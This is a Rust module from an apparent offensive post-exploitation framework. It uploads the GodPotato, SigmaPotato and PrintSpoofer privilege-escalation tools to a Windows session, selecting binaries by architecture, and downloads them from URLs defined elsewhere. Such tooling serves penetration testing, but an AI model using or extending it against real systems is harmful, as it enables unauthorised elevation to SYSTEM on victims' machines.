//! Module: upload Windows privilege escalation potato binaries.

use crate::core::App;
use crate::error::Result;
use crate::modules::{upload_url, urls, wrong_os, Module};
use crate::session::Os;

/// Upload GodPotato, SigmaPotato or PrintSpoofer to a Windows target.
pub struct UploadPotato;

impl Module for UploadPotato {
    fn name(&self) -> &'static str {
        "upload_potato"
    }

    fn category(&self) -> &'static str {
        "Privilege Escalation"
    }

    fn description(&self) -> &'static str {
        "Upload {GodPotato, SigmaPotato, PrintSpoofer}"
    }

    fn run(&self, app: &mut App, session_id: u32, args: &str) -> Result<()> {
        let Some(meta) = app.session_meta(session_id) else {
            return Ok(());
        };
        if meta.os != Some(Os::Windows) {
            return wrong_os(app, "Windows");
        }
        let requested: Vec<String> = if args.trim().is_empty() {
            vec![
                "GodPotato".to_string(),
                "SigmaPotato".to_string(),
                "PrintSpoofer".to_string(),
            ]
        } else {
            args.split_whitespace().map(|s| s.to_string()).collect()
        };
        for tool in requested {
            let key = match tool.as_str() {
                "GodPotato" => Some("godpotato"),
                "SigmaPotato" => Some("sigmapotato"),
                "PrintSpoofer" => {
                    if meta.arch == "x64-based_PC" {
                        Some("printspoofer64")
                    } else if meta.arch == "x86-based_PC" {
                        Some("printspoofer32")
                    } else {
                        app.logger
                            .error("PrintSpoofer: No predefined binary to upload");
                        None
                    }
                }
                other => {
                    app.logger.error(&format!("Unknown tool: {other}"));
                    None
                }
            };
            if let Some(url) = key.and_then(urls::url) {
                upload_url(app, session_id, url, None);
            }
        }
        Ok(())
    }
}
